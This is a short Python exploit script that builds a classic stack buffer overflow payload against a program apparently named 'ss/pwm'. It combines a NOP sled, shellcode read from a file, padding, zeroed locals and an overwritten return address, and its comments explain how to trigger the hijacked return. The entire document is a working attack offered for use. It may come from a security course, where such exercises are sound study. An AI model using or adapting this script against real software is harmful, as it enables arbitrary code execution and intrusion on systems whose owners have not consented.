#! /usr/bin/python3
# Stack smashing exploit for ss/pwm.
# After the overflow, send "quit" to break the loop and trigger the return.
# Usage: python3 sc_xploit_pwm.py <shellcode> <buffer_addr> <fp_offset> <nop_len>

import sys, struct, os, time

if len(sys.argv) != 5:
    print("Usage: " + sys.argv[0] + " shellcode_file address fp_offset nop_sled_length")
    exit(1)

shellcode_file  = sys.argv[1]
fp_offset       = int(sys.argv[3])
nop_sled_length = int(sys.argv[4])

with open(shellcode_file, mode='rb') as f:
    shell_code = f.read()

# "quit\0" will overwrite line[0..4] in the next gets() call, so land at +8
address = struct.pack('l', int(sys.argv[2], 16) + 8)

if nop_sled_length + len(shell_code) > 256:
    print("Shellcode + NOP sled too large!")
    exit(1)

buf_fill    = (b'\x90' * nop_sled_length) + shell_code
buf_fill   += b'X' * (256 - len(buf_fill))
locals_zone = b'\x00' * (fp_offset - 256)  # zero locals so pwm=NULL, quit succeeds
fp_padding  = b'X' * 8
ra          = address

sys.stdout.buffer.write(buf_fill + locals_zone + fp_padding + ra + b'\n')
sys.stdout.buffer.flush()
time.sleep(0.2)  # wait for pwm's first gets() to complete before shell input arrives
